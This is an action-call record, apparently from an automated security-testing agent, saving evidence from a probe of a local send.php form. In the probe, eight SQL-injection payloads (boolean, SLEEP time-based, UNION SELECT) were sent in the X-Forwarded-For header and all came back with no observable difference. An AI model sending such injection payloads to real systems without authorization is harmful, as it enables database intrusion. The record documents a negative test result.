# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"do_http_request POST /send.php with X-Forwarded-For injection payloads","evidence_content":"主体: POST http://127.0.0.1:33084/send.php，HTTP 头 X-Forwarded-For 注入。动作: 表单固定 email=e@t.com\u0026fullname=a\u0026phone=1\u0026subject=s，X-Forwarded-For 取 1.2.3.4、1.2.3.4'、1.2.3.4\"、1.2.3.4' AND '1'='1、1.2.3.4' AND '1'='2、1.2.3.4' AND SLEEP(3)-- -、0.0.0.0' UNION SELECT 1,2,3,4-- -、1.2.3.4'||(SELECT SLEEP(3))||' 共 8 变体，顺序发送。观测: 8 包全部 302 Found，Content-Length 18555，body_size 18568，耗时 4-14ms；布尔对、UNION、SLEEP 在 XFF 头中均无状态码/长度/耗时差异。控制含义: X-Forwarded-For 未进入 SQL 语句（可能仅被记录或忽略），头部注入通道不成立。","evidence_id":"exploit_xff_header_negative","identifier":"save_xff_header_probe","tool_name":"do_http_request"}
```

